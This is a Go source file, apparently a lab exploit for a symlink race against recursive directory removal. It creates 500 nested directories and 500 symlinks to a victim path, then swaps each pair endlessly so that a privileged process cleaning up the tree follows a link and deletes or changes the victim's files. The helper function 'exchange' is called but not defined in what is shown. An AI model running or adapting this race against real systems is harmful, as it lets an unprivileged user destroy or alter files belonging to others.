// Race courses an account that does not want a directory of its own removed
// safely: it makes directories in TREE, and keeps exchanging each one with a
// link to VICTIM, so that whoever removes TREE may remove what VICTIM has. It
// runs on a target of the lab.
package main

import (
	"fmt"
	"os"
	"path/filepath"
	"strconv"
)

// main takes the tree, the directory for the links and the victim, in this
// order.
func main() {
	if err := race(os.Args[1], os.Args[2], os.Args[3]); err != nil {
		fmt.Fprintln(os.Stderr, err)
		os.Exit(1)
	}
}

// race makes directories in tree and links to the victim in links, then keeps
// swapping the two until it is killed: a recursive change that follows a link
// reaches the victim. It prints "ready" when the swapping begins.
func race(tree, links, victim string) error {
	const n = 500
	for i := range n {
		name := strconv.Itoa(i)
		if err := os.MkdirAll(filepath.Join(tree, name, "a", "b"), 0o755); err != nil {
			return err
		}
		if err := os.Symlink(victim, filepath.Join(links, name)); err != nil {
			return err
		}
	}
	fmt.Println("ready")
	for {
		for i := range n {
			name := strconv.Itoa(i)
			// fails once the directory is gone, or no longer ours
			exchange(filepath.Join(tree, name), filepath.Join(links, name))
		}
	}
}
